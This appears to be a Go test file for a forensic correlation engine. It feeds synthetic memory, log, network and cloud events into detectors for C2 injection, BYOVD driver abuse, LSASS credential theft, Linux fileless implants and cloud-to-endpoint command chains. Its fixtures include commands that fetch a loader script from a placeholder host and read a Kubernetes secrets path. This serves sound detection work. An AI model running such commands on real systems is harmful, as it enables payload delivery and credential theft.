package correlate

import (
	"strings"
	"testing"
	"time"

	"tracefall/internal/hostid"
	"tracefall/internal/model"
)

func TestBuildMemoryThreeWayChains_Chain1_MemoryInjectionToC2(t *testing.T) {
	base := time.Date(2026, 8, 10, 14, 0, 0, 0, time.UTC)

	events := []model.Event{
		// Anchor 1: FindEvil PE_INJECT on WKSTN-01 PID 4200
		{
			ID: "inj-1", CaseID: "case-c1", CollectionID: "col-mem", Host: "WKSTN-01.example.com",
			Timestamp: base, ArtifactType: model.ArtifactMemoryAnalysis, EventType: corrEventMemoryFindEvilHit,
			ProcessName: "svchost.exe", PID: 4200,
			Extra: map[string]string{"findevil_type": "PE_INJECT", "evidence_kind": "memory", "address": "0x1a000000"},
		},
		// Anchor 2: Memory active socket for same host & PID to external RFC 5737 C2 IP
		{
			ID: "sock-1", CaseID: "case-c1", CollectionID: "col-mem", Host: "WKSTN-01",
			Timestamp: base.Add(15 * time.Second), ArtifactType: model.ArtifactMemoryAnalysis, EventType: model.EventNetworkConnection,
			ProcessName: "svchost.exe", PID: 4200, NetworkSource: "10.0.10.25", NetworkDest: "198.51.100.42", NetworkDestPort: 443,
			Extra: map[string]string{"evidence_kind": "memory"},
		},
		// Anchor 3: Suricata IDS alert to same external C2 IP within 30 minutes
		{
			ID: "suri-1", CaseID: "case-c1", CollectionID: "col-net",
			Timestamp: base.Add(3 * time.Minute), ArtifactType: model.ArtifactSuricataEVE, EventType: model.EventNetworkAlert,
			NetworkSource: "10.0.10.25", NetworkDest: "198.51.100.42", NetworkDestPort: 443,
			Extra: map[string]string{"alert_signature": "ET MALWARE Synthetic C2 Beacon"},
		},
		// Negative 1: Wrong PID on memory socket
		{
			ID: "sock-wrong-pid", CaseID: "case-c1", CollectionID: "col-mem", Host: "WKSTN-01",
			Timestamp: base.Add(20 * time.Second), ArtifactType: model.ArtifactMemoryAnalysis, EventType: model.EventNetworkConnection,
			ProcessName: "other.exe", PID: 9999, NetworkSource: "10.0.10.25", NetworkDest: "203.0.113.99", NetworkDestPort: 443,
			Extra: map[string]string{"evidence_kind": "memory"},
		},
		// Negative 2: Loopback destination
		{
			ID: "sock-loopback", CaseID: "case-c1", CollectionID: "col-mem", Host: "WKSTN-01",
			Timestamp: base.Add(25 * time.Second), ArtifactType: model.ArtifactMemoryAnalysis, EventType: model.EventNetworkConnection,
			ProcessName: "svchost.exe", PID: 4200, NetworkSource: "127.0.0.1", NetworkDest: "127.0.0.1", NetworkDestPort: 8080,
			Extra: map[string]string{"evidence_kind": "memory"},
		},
		// Negative 3: Sensor event outside ±30m window (2 hours later)
		{
			ID: "suri-late", CaseID: "case-c1", CollectionID: "col-net",
			Timestamp: base.Add(2 * time.Hour), ArtifactType: model.ArtifactSuricataEVE, EventType: model.EventNetworkAlert,
			NetworkSource: "10.0.10.25", NetworkDest: "203.0.113.77", NetworkDestPort: 443,
		},
		{
			ID: "sock-late-dst", CaseID: "case-c1", CollectionID: "col-mem", Host: "WKSTN-01",
			Timestamp: base.Add(10 * time.Second), ArtifactType: model.ArtifactMemoryAnalysis, EventType: model.EventNetworkConnection,
			ProcessName: "svchost.exe", PID: 4200, NetworkSource: "10.0.10.25", NetworkDest: "203.0.113.77", NetworkDestPort: 443,
			Extra: map[string]string{"evidence_kind": "memory"},
		},
	}

	reg := hostid.Build(events)
	corrs := BuildMemoryThreeWayChains("case-c1", events, reg)
	if len(corrs) != 1 {
		t.Fatalf("got %d correlations, want 1: %+v", len(corrs), corrs)
	}
	c := corrs[0]
	if c.Type != corrMemoryInjectionToC2 {
		t.Fatalf("got type %q, want %q", c.Type, corrMemoryInjectionToC2)
	}
	if len(c.EventIDs) != 3 {
		t.Fatalf("expected 3 event IDs, got %v", c.EventIDs)
	}
	if !strings.Contains(c.Description, "198.51.100.42") || !strings.Contains(c.Description, "FindEvil:PE_INJECT") {
		t.Errorf("unexpected description: %s", c.Description)
	}

	// Undated memory snapshot + dated sensor must also correlate and never print 0001-01-01.
	undated := []model.Event{
		{
			ID: "u-inj", CaseID: "case-c1", CollectionID: "col-u", Host: "WKSTN-02.example.com",
			ArtifactType: model.ArtifactMemoryAnalysis, EventType: corrEventMemoryVADRegion,
			ProcessName: "rundll32.exe", PID: 500,
			Extra: map[string]string{"vad_anomaly": "module_stomping_candidate", "evidence_kind": "memory"},
		},
		{
			ID: "u-sock", CaseID: "case-c1", CollectionID: "col-u", Host: "WKSTN-02.example.com",
			ArtifactType: model.ArtifactMemoryAnalysis, EventType: model.EventNetworkConnection,
			ProcessName: "rundll32.exe", PID: 500, NetworkSource: "10.0.10.26", NetworkDest: "192.0.2.55", NetworkDestPort: 8443,
			Extra: map[string]string{"evidence_kind": "memory"},
		},
		{
			ID: "u-tls", CaseID: "case-c1", CollectionID: "col-net", Timestamp: base,
			ArtifactType: model.ArtifactZeekLog, EventType: model.EventTLSHandshake,
			NetworkSource: "10.0.10.26", NetworkDest: "192.0.2.55", NetworkDestPort: 8443,
			Extra: map[string]string{"tls_server_name": "c2.example.org"},
		},
	}
	uCorrs := BuildMemoryThreeWayChains("case-c1", undated, hostid.Build(undated))
	if len(uCorrs) != 1 {
		t.Fatalf("undated snapshot got %d correlations, want 1", len(uCorrs))
	}
	if strings.Contains(uCorrs[0].Description, "0001-01-01") {
		t.Errorf("undated correlation printed zero year: %s", uCorrs[0].Description)
	}
}

func TestBuildMemoryThreeWayChains_Chain2_BYOVDEDRBlinding(t *testing.T) {
	base := time.Date(2026, 8, 10, 15, 0, 0, 0, time.UTC)

	events := []model.Event{
		// Full 3-way on SRV-01: Memory BYOVD + Disk 7045 + Memory Callback Zeroed + ETW Patch
		{
			ID: "drv-1", CaseID: "case-c2", CollectionID: "col-mem", Host: "SRV-01.example.com",
			Timestamp: base, ArtifactType: model.ArtifactMemoryAnalysis, EventType: corrEventMemoryKernelModule,
			Extra: map[string]string{"driver_name": "RTCore64.sys", "module_state": "loaded"},
		},
		{
			ID: "svc-1", CaseID: "case-c2", CollectionID: "col-evtx", Host: "SRV-01",
			Timestamp: base.Add(-2 * time.Hour), ArtifactType: model.ArtifactWindowsEventLog, EventType: model.EventServiceInstall,
			FilePath: `C:\Windows\Temp\RTCore64.sys`,
			Extra:    map[string]string{"service_name": "MicroStarDrv"},
		},
		{
			ID: "cb-1", CaseID: "case-c2", CollectionID: "col-mem", Host: "SRV-01.example.com",
			Timestamp: base, ArtifactType: model.ArtifactMemoryAnalysis, EventType: corrEventMemoryKernelCallback,
			Extra: map[string]string{"callback_type": "PsSetCreateProcessNotifyRoutine", "module": "UNKNOWN", "callback_address": "0x0"},
		},
		{
			ID: "etw-1", CaseID: "case-c2", CollectionID: "col-mem", Host: "SRV-01.example.com",
			Timestamp: base, ArtifactType: model.ArtifactMemoryAnalysis, EventType: corrEventMemoryETWPatch,
			ProcessName: "edr_killer.exe", PID: 1337, Extra: map[string]string{"function": "EtwEventWrite"},
		},
		// 2-way on SRV-02: Unloaded BYOVD + Disk 7045 only (no memory blinding leg)
		{
			ID: "drv-2", CaseID: "case-c2", CollectionID: "col-mem2", Host: "SRV-02.example.com",
			Timestamp: base, ArtifactType: model.ArtifactMemoryAnalysis, EventType: corrEventMemoryKernelModule,
			Extra: map[string]string{"driver_name": "dbutil_2_3.sys", "module_state": "unloaded"},
		},
		{
			ID: "svc-2", CaseID: "case-c2", CollectionID: "col-evtx2", Host: "SRV-02.example.com",
			Timestamp: base.Add(-30 * time.Minute), ArtifactType: model.ArtifactWindowsEventLog, EventType: model.EventServiceInstall,
			FilePath: `C:\Users\Public\dbutil_2_3.sys`,
			Extra:    map[string]string{"service_name": "DBUtil23"},
		},
		// Negative: benign driver on SRV-03
		{
			ID: "drv-benign", CaseID: "case-c2", CollectionID: "col-mem3", Host: "SRV-03.example.com",
			Timestamp: base, ArtifactType: model.ArtifactMemoryAnalysis, EventType: corrEventMemoryKernelModule,
			Extra: map[string]string{"driver_name": "ntfs.sys", "module_state": "loaded"},
		},
		// Negative: BYOVD driver on SRV-04 whose 7045 is 48 hours away (outside ±24h)
		{
			ID: "drv-4", CaseID: "case-c2", CollectionID: "col-mem4", Host: "SRV-04.example.com",
			Timestamp: base, ArtifactType: model.ArtifactMemoryAnalysis, EventType: corrEventMemoryKernelModule,
			Extra: map[string]string{"driver_name": "gdrv.sys", "module_state": "loaded"},
		},
		{
			ID: "svc-4-old", CaseID: "case-c2", CollectionID: "col-evtx4", Host: "SRV-04.example.com",
			Timestamp: base.Add(-48 * time.Hour), ArtifactType: model.ArtifactWindowsEventLog, EventType: model.EventServiceInstall,
			FilePath: `C:\Temp\gdrv.sys`,
		},
	}

	corrs := BuildMemoryThreeWayChains("case-c2", events, hostid.Build(events))
	if len(corrs) != 2 {
		t.Fatalf("got %d correlations, want 2: %+v", len(corrs), corrs)
	}

	found3Way, found2Way := false, false
	for _, c := range corrs {
		if c.Type != corrBYOVDEDRBlinding {
			t.Fatalf("unexpected type %q", c.Type)
		}
		if strings.Contains(c.Title, "3-way BYOVD EDR blinding chain") && strings.Contains(c.Title, "rtcore64.sys") {
			found3Way = true
			if len(c.EventIDs) != 4 {
				t.Errorf("expected 4 event IDs on 3-way BYOVD chain, got %v", c.EventIDs)
			}
		}
		if strings.Contains(c.Title, "2-way BYOVD") && strings.Contains(c.Title, "dbutil_2_3.sys") {
			found2Way = true
			if len(c.EventIDs) != 2 {
				t.Errorf("expected 2 event IDs on 2-way BYOVD chain, got %v", c.EventIDs)
			}
		}
	}
	if !found3Way || !found2Way {
		t.Fatalf("missing expected BYOVD chains: found3Way=%v found2Way=%v (%+v)", found3Way, found2Way, corrs)
	}
}

func TestBuildMemoryThreeWayChains_Chain3_LSASSCredToLateral(t *testing.T) {
	base := time.Date(2026, 8, 10, 16, 0, 0, 0, time.UTC)

	events := []model.Event{
		// Establish WKSTN-01 -> 192.0.2.15 in hostid.Registry via a memory socket
		{
			ID: "mem-ip-1", CaseID: "case-c3", CollectionID: "col-mem", Host: "WKSTN-01",
			Timestamp: base, ArtifactType: model.ArtifactMemoryAnalysis, EventType: model.EventNetworkConnection,
			NetworkSource: "192.0.2.15", NetworkDest: "192.0.2.20", NetworkDestPort: 445,
			Extra: map[string]string{"evidence_kind": "memory"},
		},
		// Anchor 1: High-rights LSASS handle by non-allowlisted process on WKSTN-01
		{
			ID: "lsass-h1", CaseID: "case-c3", CollectionID: "col-mem", Host: "WKSTN-01",
			Timestamp: base, ArtifactType: model.ArtifactMemoryAnalysis, EventType: corrEventMemoryHandle,
			ProcessName: "dumpit.exe", PID: 3110,
			Extra: map[string]string{"handle_type": "Process", "handle_name": "lsass.exe (680)", "granted_access": "0x001fffff"},
		},
		// Anchor 2a: Lateral network logon (type 3) on SRV-DC01 from WKSTN-01's IP within 20 minutes
		{
			ID: "lat-4624", CaseID: "case-c3", CollectionID: "col-dc", Host: "SRV-DC01",
			Timestamp: base.Add(20 * time.Minute), ArtifactType: model.ArtifactWindowsEventLog, EventType: model.EventLogonSuccess,
			User: "svc_backup", NetworkSource: "192.0.2.15",
			Extra: map[string]string{"logon_type": "3"},
		},
		// Anchor 2b: SMB share access (5140) on SRV-DC01 from WKSTN-01's IP
		{
			ID: "lat-5140", CaseID: "case-c3", CollectionID: "col-dc", Host: "SRV-DC01",
			Timestamp: base.Add(21 * time.Minute), ArtifactType: model.ArtifactWindowsEventLog, EventType: model.EventSMBShareAccess,
			User: "svc_backup", NetworkSource: "192.0.2.15",
		},
		// Negative 1: Outside +4h window (5 hours later)
		{
			ID: "lat-too-late", CaseID: "case-c3", CollectionID: "col-dc", Host: "SRV-APP02",
			Timestamp: base.Add(5 * time.Hour), ArtifactType: model.ArtifactWindowsEventLog, EventType: model.EventLogonSuccess,
			User: "svc_backup", NetworkSource: "192.0.2.15",
			Extra: map[string]string{"logon_type": "3"},
		},
		// Negative 2: Allowlisted EDR process holding LSASS handle on WKSTN-09
		{
			ID: "lsass-edr", CaseID: "case-c3", CollectionID: "col-mem9", Host: "WKSTN-09",
			Timestamp: base, ArtifactType: model.ArtifactMemoryAnalysis, EventType: corrEventMemoryHandle,
			ProcessName: "MsMpEng.exe", PID: 1200,
			Extra: map[string]string{"handle_type": "Process", "handle_name": "lsass.exe (600)", "granted_access": "0x001fffff"},
		},
		{
			ID: "lat-edr-host", CaseID: "case-c3", CollectionID: "col-evtx9", Host: "WKSTN-09",
			Timestamp: base.Add(5 * time.Minute), ArtifactType: model.ArtifactWindowsEventLog, EventType: model.EventLogonExplicitCreds,
			User: "admin",
		},
		// Positive 2: Undated LSASS minidump + explicit creds (4648) on same host WKSTN-05
		{
			ID: "dmp-lsass", CaseID: "case-c3", CollectionID: "col-dmp", Host: "WKSTN-05",
			ArtifactType: model.ArtifactWindowsMinidump, EventType: corrEventMinidumpSummary,
			FilePath: `C:\Users\Public\lsass.dmp`,
			Extra:    map[string]string{"lsass_signature_match": "true"},
		},
		{
			ID: "lat-4648", CaseID: "case-c3", CollectionID: "col-evtx5", Host: "WKSTN-05",
			Timestamp: base.Add(10 * time.Minute), ArtifactType: model.ArtifactWindowsEventLog, EventType: model.EventLogonExplicitCreds,
			User: "jdoe",
		},
	}

	reg := hostid.Build(events)
	corrs := BuildMemoryThreeWayChains("case-c3", events, reg)
	if len(corrs) != 2 {
		t.Fatalf("got %d correlations, want 2: %+v", len(corrs), corrs)
	}
	foundCrossHost, foundMinidump := false, false
	for _, c := range corrs {
		if c.Type != corrLSASSCredToLateral {
			t.Fatalf("unexpected type %q", c.Type)
		}
		if strings.Contains(c.Description, "192.0.2.15") && strings.Contains(c.Title, "SRV-DC01") {
			foundCrossHost = true
			if len(c.EventIDs) != 3 {
				t.Errorf("expected 3 event IDs on cross-host LSASS chain, got %v", c.EventIDs)
			}
		}
		if strings.Contains(c.Description, "LSASS minidump") && strings.Contains(c.Title, "WKSTN-05") {
			foundMinidump = true
			if strings.Contains(c.Description, "0001-01-01") {
				t.Errorf("undated minidump chain printed zero year: %s", c.Description)
			}
		}
	}
	if !foundCrossHost || !foundMinidump {
		t.Fatalf("missing expected LSASS chains: crossHost=%v minidump=%v (%+v)", foundCrossHost, foundMinidump, corrs)
	}
}

func TestBuildMemoryThreeWayChains_Chain4_LinuxFilelessImplant(t *testing.T) {
	base := time.Date(2026, 8, 10, 17, 0, 0, 0, time.UTC)

	events := []model.Event{
		// Positive 1: Linux memfd_fileless + Linux memory outbound socket + Suricata alert
		{
			ID: "lin-map-1", CaseID: "case-c4", CollectionID: "col-lin", Host: "lin-web-01.example.org",
			Timestamp: base, ArtifactType: model.ArtifactMemoryAnalysis, EventType: corrEventMemoryLinuxProcMap,
			ProcessName: "kworker_fake", PID: 2345,
			Extra: map[string]string{"anomaly": "memfd_fileless", "path": "memfd:payload (deleted)", "memory_os": "linux"},
		},
		{
			ID: "lin-sock-1", CaseID: "case-c4", CollectionID: "col-lin", Host: "lin-web-01.example.org",
			Timestamp: base.Add(10 * time.Second), ArtifactType: model.ArtifactMemoryAnalysis, EventType: model.EventNetworkConnection,
			ProcessName: "kworker_fake", PID: 2345, NetworkSource: "10.10.0.14", NetworkDest: "203.0.113.88", NetworkDestPort: 4444,
			Extra: map[string]string{"memory_os": "linux", "evidence_kind": "memory"},
		},
		{
			ID: "lin-suri-1", CaseID: "case-c4", CollectionID: "col-net",
			Timestamp: base.Add(2 * time.Minute), ArtifactType: model.ArtifactSuricataEVE, EventType: model.EventNetworkAlert,
			NetworkSource: "10.10.0.14", NetworkDest: "203.0.113.88", NetworkDestPort: 4444,
			Extra: map[string]string{"alert_signature": "ET MALWARE Linux ELF Implant C2"},
		},
		// Positive 2: Linux eBPF rootkit (kernel-scoped PID 0) + Linux memory socket + Zeek TLS
		{
			ID: "lin-ebpf-1", CaseID: "case-c4", CollectionID: "col-lin2", Host: "lin-db-02.example.org",
			Timestamp: base, ArtifactType: model.ArtifactMemoryAnalysis, EventType: corrEventMemoryLinuxEBPF,
			Extra: map[string]string{"prog_name": "hidden_c2_tap", "prog_type": "KPROBE", "memory_os": "linux"},
		},
		{
			ID: "lin-sock-2", CaseID: "case-c4", CollectionID: "col-lin2", Host: "lin-db-02.example.org",
			Timestamp: base.Add(5 * time.Second), ArtifactType: model.ArtifactMemoryAnalysis, EventType: model.EventNetworkConnection,
			ProcessName: "sshd", PID: 901, NetworkSource: "10.10.0.22", NetworkDest: "198.51.100.77", NetworkDestPort: 443,
			Extra: map[string]string{"memory_os": "linux", "evidence_kind": "memory"},
		},
		{
			ID: "lin-zeek-2", CaseID: "case-c4", CollectionID: "col-net",
			Timestamp: base.Add(1 * time.Minute), ArtifactType: model.ArtifactZeekLog, EventType: model.EventTLSHandshake,
			NetworkSource: "10.10.0.22", NetworkDest: "198.51.100.77", NetworkDestPort: 443,
			Extra: map[string]string{"tls_server_name": "edge.example.org"},
		},
		// Negative: benign memfd:pulseaudio should never trigger
		{
			ID: "lin-benign", CaseID: "case-c4", CollectionID: "col-lin3", Host: "lin-desk-03.example.org",
			Timestamp: base, ArtifactType: model.ArtifactMemoryAnalysis, EventType: corrEventMemoryLinuxProcMap,
			ProcessName: "pulseaudio", PID: 1001,
			Extra: map[string]string{"anomaly": "memfd_fileless", "path": "memfd:pulseaudio (deleted)"},
		},
		{
			ID: "lin-sock-3", CaseID: "case-c4", CollectionID: "col-lin3", Host: "lin-desk-03.example.org",
			Timestamp: base, ArtifactType: model.ArtifactMemoryAnalysis, EventType: model.EventNetworkConnection,
			ProcessName: "pulseaudio", PID: 1001, NetworkSource: "10.10.0.33", NetworkDest: "203.0.113.88", NetworkDestPort: 4444,
			Extra: map[string]string{"memory_os": "linux", "evidence_kind": "memory"},
		},
	}

	corrs := BuildMemoryThreeWayChains("case-c4", events, hostid.Build(events))
	if len(corrs) != 2 {
		t.Fatalf("got %d correlations, want 2: %+v", len(corrs), corrs)
	}
	for _, c := range corrs {
		if c.Type != corrLinuxFilelessImplant {
			t.Fatalf("unexpected type %q", c.Type)
		}
		if len(c.EventIDs) != 3 {
			t.Errorf("expected 3 event IDs on Linux 3-way chain, got %v", c.EventIDs)
		}
	}
}

func TestBuildMemoryThreeWayChains_Chain5_CloudControlPlaneToMemory(t *testing.T) {
	base := time.Date(2026, 8, 10, 18, 0, 0, 0, time.UTC)

	events := []model.Event{
		// Positive 1: AWS SSM SendCommand -> Endpoint RAM ProcessCreate (with secret redaction check)
		{
			ID: "ssm-1", CaseID: "case-c5", CollectionID: "col-cloud", Host: "aws-control-plane",
			Timestamp: base, ArtifactType: "aws_cloudtrail", EventType: "cloud_audit",
			User:        "arn:aws:sts::123456789012:assumed-role/ops/responder",
			CommandLine: `aws ssm send-command --instance-ids i-0abc1234example --parameters 'commands=["curl https://ops:SecretSSMToken88@files.example.org/stage_loader.sh"]'`,
			Extra: map[string]string{
				"event_name":      "SendCommand",
				"target_instance": "i-0abc1234example",
				"target_host":     "APP-CLOUD-01",
			},
		},
		{
			ID: "ram-proc-1", CaseID: "case-c5", CollectionID: "col-mem", Host: "APP-CLOUD-01.example.com",
			Timestamp: base.Add(8 * time.Minute), ArtifactType: model.ArtifactMemoryAnalysis, EventType: model.EventProcessCreate,
			ProcessName: "bash", PID: 6102,
			CommandLine: `bash -c "curl https://files.example.org/stage_loader.sh"`,
			Extra:       map[string]string{"evidence_kind": "memory", "instance_id": "i-0abc1234example"},
		},
		// Positive 2: Kubernetes pods/exec -> undated EventMemoryConsole on matching pod
		{
			ID: "k8s-1", CaseID: "case-c5", CollectionID: "col-k8s",
			Timestamp: base.Add(15 * time.Minute), ArtifactType: "k8s_audit", EventType: "k8s_audit",
			User:  "system:serviceaccount:prod:deployer",
			Extra: map[string]string{"operation": "pods/exec", "pod_name": "api-worker-7f9c", "command": "cat /var/run/secrets/token_check"},
		},
		{
			ID: "ram-con-1", CaseID: "case-c5", CollectionID: "col-mem-k8s", Host: "api-worker-7f9c",
			ArtifactType: model.ArtifactMemoryAnalysis, EventType: model.EventMemoryConsole,
			CommandLine: "cat /var/run/secrets/token_check",
			Extra:       map[string]string{"evidence_kind": "memory", "pod_name": "api-worker-7f9c"},
		},
		// Negative 1: Outside +2h time window (+3 hours later)
		{
			ID: "ram-late", CaseID: "case-c5", CollectionID: "col-mem", Host: "APP-CLOUD-01.example.com",
			Timestamp: base.Add(3 * time.Hour), ArtifactType: model.ArtifactMemoryAnalysis, EventType: model.EventProcessCreate,
			ProcessName: "bash", PID: 7777,
			Extra: map[string]string{"evidence_kind": "memory", "instance_id": "i-0abc1234example"},
		},
		// Negative 2: Different host (APP-CLOUD-99) must not match APP-CLOUD-01
		{
			ID: "ram-other-host", CaseID: "case-c5", CollectionID: "col-mem-other", Host: "APP-CLOUD-99.example.com",
			Timestamp: base.Add(5 * time.Minute), ArtifactType: model.ArtifactMemoryAnalysis, EventType: model.EventProcessCreate,
			ProcessName: "bash", PID: 8888,
			Extra: map[string]string{"evidence_kind": "memory", "instance_id": "i-0other9999"},
		},
	}

	corrs := BuildMemoryThreeWayChains("case-c5", events, hostid.Build(events))
	if len(corrs) != 2 {
		t.Fatalf("got %d correlations, want 2: %+v", len(corrs), corrs)
	}
	foundSSM, foundK8s := false, false
	for _, c := range corrs {
		if c.Type != corrCloudToMemory {
			t.Fatalf("unexpected type %q", c.Type)
		}
		if strings.Contains(c.Title, "AWS SSM SendCommand") {
			foundSSM = true
			if len(c.EventIDs) != 2 {
				t.Errorf("expected 2 event IDs (late event excluded), got %v", c.EventIDs)
			}
			if strings.Contains(c.Description, "SecretSSMToken88") {
				t.Errorf("expected URL credential secret to be redacted: %s", c.Description)
			}
			if !strings.Contains(c.Description, "<redacted>") {
				t.Errorf("expected <redacted> marker in description: %s", c.Description)
			}
		}
		if strings.Contains(c.Title, "Kubernetes pods/exec") {
			foundK8s = true
			if strings.Contains(c.Description, "0001-01-01") {
				t.Errorf("undated console event printed zero year: %s", c.Description)
			}
		}
	}
	if !foundSSM || !foundK8s {
		t.Fatalf("missing expected cloud-to-memory chains: ssm=%v k8s=%v (%+v)", foundSSM, foundK8s, corrs)
	}
}

func TestCorrelateRun_EndToEndAllFiveMemoryChainsAndDeterminism(t *testing.T) {
	base := time.Date(2026, 8, 12, 9, 0, 0, 0, time.UTC)

	events := []model.Event{
		// Chain 1: Memory Injection -> C2
		{
			ID: "e1-inj", CaseID: "case-e2e", CollectionID: "col-1", Host: "WS-E2E-01",
			Timestamp: base, ArtifactType: model.ArtifactMemoryAnalysis, EventType: corrEventMemoryFindEvilHit,
			ProcessName: "dllhost.exe", PID: 2100,
			Extra: map[string]string{"findevil_type": "PROC_HOLLOW", "evidence_kind": "memory"},
		},
		{
			ID: "e1-sock", CaseID: "case-e2e", CollectionID: "col-1", Host: "WS-E2E-01",
			Timestamp: base.Add(5 * time.Second), ArtifactType: model.ArtifactMemoryAnalysis, EventType: model.EventNetworkConnection,
			ProcessName: "dllhost.exe", PID: 2100, NetworkSource: "10.20.0.10", NetworkDest: "198.51.100.10", NetworkDestPort: 443,
			Extra: map[string]string{"evidence_kind": "memory"},
		},
		{
			ID: "e1-net", CaseID: "case-e2e", CollectionID: "col-net",
			Timestamp: base.Add(30 * time.Second), ArtifactType: model.ArtifactZeekLog, EventType: model.EventNetworkConnection,
			NetworkSource: "10.20.0.10", NetworkDest: "198.51.100.10", NetworkDestPort: 443,
		},

		// Chain 2: BYOVD EDR Blinding
		{
			ID: "e2-drv", CaseID: "case-e2e", CollectionID: "col-1", Host: "WS-E2E-01",
			Timestamp: base.Add(1 * time.Minute), ArtifactType: model.ArtifactMemoryAnalysis, EventType: corrEventMemoryKernelModule,
			Extra: map[string]string{"driver_name": "procexp152.sys", "module_state": "loaded"},
		},
		{
			ID: "e2-svc", CaseID: "case-e2e", CollectionID: "col-evtx", Host: "WS-E2E-01",
			Timestamp: base.Add(-10 * time.Minute), ArtifactType: model.ArtifactWindowsEventLog, EventType: model.EventServiceInstall,
			FilePath: `C:\Windows\System32\drivers\procexp152.sys`,
		},
		{
			ID: "e2-cb", CaseID: "case-e2e", CollectionID: "col-1", Host: "WS-E2E-01",
			Timestamp: base.Add(1 * time.Minute), ArtifactType: model.ArtifactMemoryAnalysis, EventType: corrEventMemoryKernelCallback,
			Extra: map[string]string{"module": "UNKNOWN", "callback_address": "0x0"},
		},

		// Chain 3: LSASS Credential Theft -> Lateral Movement
		{
			ID: "e3-sk", CaseID: "case-e2e", CollectionID: "col-1", Host: "WS-E2E-01",
			Timestamp: base.Add(2 * time.Minute), ArtifactType: model.ArtifactMemoryAnalysis, EventType: corrEventMemorySkeletonKey,
			Extra: map[string]string{"skeleton_key_found": "true"},
		},
		{
			ID: "e3-lat", CaseID: "case-e2e", CollectionID: "col-evtx2", Host: "DC-E2E-01",
			Timestamp: base.Add(15 * time.Minute), ArtifactType: model.ArtifactWindowsEventLog, EventType: model.EventLogonSuccess,
			User: "da_synthetic", NetworkSource: "10.20.0.10",
			Extra: map[string]string{"logon_type": "3"},
		},

		// Chain 4: Linux Fileless Implant
		{
			ID: "e4-map", CaseID: "case-e2e", CollectionID: "col-lin", Host: "LIN-E2E-01",
			Timestamp: base.Add(3 * time.Minute), ArtifactType: model.ArtifactMemoryAnalysis, EventType: corrEventMemoryLinuxProcMap,
			ProcessName: "agentd", PID: 4040,
			Extra: map[string]string{"anomaly": "deleted_executable", "path": "/tmp/agentd (deleted)", "memory_os": "linux"},
		},
		{
			ID: "e4-sock", CaseID: "case-e2e", CollectionID: "col-lin", Host: "LIN-E2E-01",
			Timestamp: base.Add(3*time.Minute + 5*time.Second), ArtifactType: model.ArtifactMemoryAnalysis, EventType: model.EventNetworkConnection,
			ProcessName: "agentd", PID: 4040, NetworkSource: "10.20.0.50", NetworkDest: "203.0.113.50", NetworkDestPort: 8443,
			Extra: map[string]string{"memory_os": "linux", "evidence_kind": "memory"},
		},
		{
			ID: "e4-suri", CaseID: "case-e2e", CollectionID: "col-net",
			Timestamp: base.Add(4 * time.Minute), ArtifactType: model.ArtifactSuricataEVE, EventType: model.EventNetworkAlert,
			NetworkSource: "10.20.0.50", NetworkDest: "203.0.113.50", NetworkDestPort: 8443,
			Extra: map[string]string{"alert_signature": "ET TROJAN Synthetic Linux Implant"},
		},

		// Chain 5: Cloud Control-Plane -> Endpoint RAM (FOR509)
		{
			ID: "e5-az", CaseID: "case-e2e", CollectionID: "col-az",
			Timestamp: base.Add(5 * time.Minute), ArtifactType: "azure_activity", EventType: "azure_activity",
			User:  "admin@example.com",
			Extra: map[string]string{"operation": "Microsoft.Compute/virtualMachines/runCommand/action", "target_vm": "VM-E2E-01"},
		},
		{
			ID: "e5-ram", CaseID: "case-e2e", CollectionID: "col-vm", Host: "VM-E2E-01",
			Timestamp: base.Add(7 * time.Minute), ArtifactType: model.ArtifactMemoryAnalysis, EventType: model.EventProcessCreate,
			ProcessName: "powershell.exe", PID: 5510,
			Extra: map[string]string{"evidence_kind": "memory"},
		},
	}

	first := Run("case-e2e", events)
	second := Run("case-e2e", events)

	if len(first) != len(second) {
		t.Fatalf("non-deterministic Run output count: %d vs %d", len(first), len(second))
	}
	seenTypes := map[string]bool{}
	for i := range first {
		if first[i].ID != second[i].ID || first[i].Type != second[i].Type {
			t.Fatalf("non-deterministic correlation at index %d: %+v vs %+v", i, first[i], second[i])
		}
		seenTypes[first[i].Type] = true
	}

	wantTypes := []string{
		corrMemoryInjectionToC2,
		corrBYOVDEDRBlinding,
		corrLSASSCredToLateral,
		corrLinuxFilelessImplant,
		corrCloudToMemory,
	}
	for _, wt := range wantTypes {
		if !seenTypes[wt] {
			t.Errorf("correlate.Run did not emit expected chain type %q; got types: %v", wt, seenTypes)
		}
	}
}
